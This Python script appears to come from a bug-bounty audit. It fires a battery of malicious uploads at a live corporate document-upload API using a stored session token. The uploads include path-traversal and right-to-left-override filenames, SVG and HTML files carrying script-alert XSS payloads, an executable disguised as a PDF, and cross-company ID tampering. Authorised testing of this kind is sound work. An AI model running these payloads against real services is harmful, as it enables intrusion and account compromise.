#!/usr/bin/env python3
"""Upload battery v2 — correct route/shape: POST /api/v3/client/client_documents/client_upload
(fields: files[], source, type, company_id, jurisdiction_id, r_agree).
Own account only. Small files."""
import json, requests, time

HANDLE = "xxssrf"
UA = "Mozilla/5.0 SAQR-security-audit/1.0"
sess = json.load(open("secrets/ct-session-a.json"))
TOK = next(c["value"] for c in sess["cookies"] if c["name"] == "token")
BASE = "https://corporatetools.onlineaccount.net"
H = {"X-HackerOne-Handle": HANDLE, "User-Agent": UA, "Authorization": f"Bearer {TOK}"}
OUT = "runs/corporatetools/upload-battery-v2.jsonl"

r = requests.get(f"{BASE}/api/v3/client/companies", headers=H, timeout=20)
comp = r.json()["result"][0]
COMPANY_ID = comp["id"]
print("company:", comp["name"], COMPANY_ID, "| keys:", sorted(comp.keys())[:20])

# jurisdiction: try company's jurisdiction_id, else fetch one
JUR = comp.get("jurisdiction_id") or comp.get("formation_jurisdiction_id")
print("jurisdiction from company:", JUR)

PDF = b"%PDF-1.4\n%SAQR-test\ntrailer<</Root 1 0 R>>\n%%EOF"
SVG = b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert("saqr-svg")</script></svg>'
HTML = b"<html><body><script>alert('saqr-html')</script></body></html>"
EXE = b"MZ\x90\x00" + b"A" * 64

def up(test_name, fname, content, ctype, doc_type="Operating Agreement",
       company_id=None, jurisdiction_id=None, source="client", r_agree="true", extra=None):
    files = [("files[]", (fname, content, ctype))]
    data = {"source": source, "type": doc_type, "company_id": company_id or COMPANY_ID,
            "jurisdiction_id": jurisdiction_id or JUR, "r_agree": r_agree}
    if extra: data.update(extra)
    t0 = time.time()
    r = requests.post(f"{BASE}/api/v3/client/client_documents/client_upload",
                      headers=H, files=files, data=data, timeout=40)
    rec = {"test": test_name, "status": r.status_code, "ms": int((time.time()-t0)*1000),
           "body": r.text[:800]}
    with open(OUT, "a") as fh:
        fh.write(json.dumps(rec) + "\n")
    return rec

# baseline
rec = up("baseline-pdf", "baseline.pdf", PDF, "application/pdf")
print("baseline.pdf        ->", rec["status"], rec["body"][:150])
JUR_OK = JUR
if rec["status"] != 200:
    # try finding jurisdiction via companies detail or a common one
    r2 = requests.get(f"{BASE}/api/v3/client/companies/{COMPANY_ID}", headers=H, timeout=20)
    print("company detail:", r2.status_code, r2.text[:300])
    import re as _re
    m = _re.search(r'"jurisdiction_id"\s*:\s*"([^"]+)"', r2.text)
    if m: JUR_OK = m.group(1); print("using JUR:", JUR_OK)
    rec = up("baseline-pdf-jur2", "baseline.pdf", PDF, "application/pdf", jurisdiction_id=JUR_OK)
    print("baseline retry      ->", rec["status"], rec["body"][:150])

JUR = JUR_OK
tests = [
    ("traversal-filename", "../../traversal.pdf", PDF, "application/pdf"),
    ("svg-xss", "xss.svg", SVG, "image/svg+xml"),
    ("html-xss", "xss.html", HTML, "text/html"),
    ("double-ext", "double.pdf.html", HTML, "text/html"),
    ("content-mismatch", "mismatch.pdf", EXE, "application/pdf"),
    ("rtlo-filename", "FDP\u202erev.pdf", PDF, "application/pdf"),
    ("wrong-doc-type", "wrongtype.pdf", PDF, "application/pdf", {"type": "Nonexistent Doc Type"}),
    ("foreign-company", "cross.pdf", PDF, "application/pdf", {"company_id": "00000000-0000-0000-0000-000000000000"}),
    ("no-source", "nosource.pdf", PDF, "application/pdf", {"source": "attacker"}),
    ("empty-file", "empty.pdf", b"", "application/pdf"),
]
for t in tests:
    name, fname, content, ct = t[:4]
    extra = t[4] if len(t) > 4 else None
    kw = {}
    if extra and "company_id" in extra: kw["company_id"] = extra.pop("company_id")
    if extra and "type" in extra: kw["doc_type"] = extra.pop("type")
    if extra and "source" in extra: kw["source"] = extra.pop("source")
    rec = up(name, fname, content, ct, **kw)
    print(f"{name:20s} -> {rec['status']} :: {rec['body'][:160]}")

print("\ndone ->", OUT)
